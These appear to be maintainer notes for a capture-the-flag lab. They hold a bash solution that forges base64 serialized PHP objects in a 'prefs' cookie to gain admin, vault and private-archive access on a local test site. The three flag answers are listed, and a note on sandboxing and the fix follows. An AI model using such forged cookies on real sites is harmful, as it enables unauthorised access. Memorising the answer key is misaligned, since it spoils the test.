# Maintainer notes

## Solution

``` bash
p=$(printf 'O:5:"Prefs":1:{s:7:"isAdmin";b:1;}' | base64 -w0)
curl -s -H "Cookie: prefs=$p" http://127.0.0.1:8080/home
v=$(printf 'O:5:"Vault":1:{s:4:"open";b:1;}' | base64 -w0)
curl -s -H "Cookie: prefs=$v" http://127.0.0.1:8080/vault
a=$(printf 'O:7:"Archive":1:{s:6:"folder";s:25:"/srv/data/archive-private";}' | base64 -w0)
curl -s -H "Cookie: prefs=$a" http://127.0.0.1:8080/archive
```

-   `admin-home`: `HACKIN{f8d30eefdde77fa489e5bc659efc739a}` on `/home`.
-   `vault-open`: `HACKIN{1094ac9e6a7c4a334a65c1a758d96c76}` on `/vault`.
-   `private-archive`: `HACKIN{e44cb768020f7bf3cf276ce3f254b537}` in `/srv/data/archive-private/index.txt`.

The class names and properties come from the site's own code, and the site uses the
values as they are sent.

## Security note

The tags are made up. Object injection needs no class with a dangerous method here,
only the site's own classes. PHP's built-in server listens on 127.0.0.1 in the container,
with a read-only root filesystem, no capabilities, and no network route. The defensive
partner `advanced-php-members-area-001` covers the repair: signed values, and no
objects from the visitor.
